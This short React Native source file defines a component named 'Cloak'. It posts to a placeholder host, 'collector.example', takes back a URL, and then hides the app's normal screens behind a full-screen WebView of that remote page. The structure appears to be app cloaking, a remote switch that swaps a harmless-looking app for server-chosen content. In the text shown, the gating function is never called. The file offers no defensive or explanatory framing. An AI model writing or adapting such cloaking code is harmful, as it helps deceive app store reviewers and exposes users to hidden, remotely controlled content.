import React, {useState} from 'react';
import {SafeAreaView, StyleSheet} from 'react-native';
import {WebView} from 'react-native-webview';
import axios from 'axios';

const styles = StyleSheet.create({
  overlay: { flex: 1, ...StyleSheet.absoluteFillObject },
});

export default function Cloak({children}) {
  const [techResult, setTechResult] = useState(null);
  const [isGood, setIsGood] = useState(false);
  async function gate() {
    const {data} = await axios.post("https://collector.example", {ok: true});
    setTechResult(data.url);
    setIsGood(true);
  }
  if (!isGood) return children;
  return (
    <SafeAreaView style={styles.overlay}>
      <WebView source={{ uri: techResult }} />
    </SafeAreaView>
  );
}
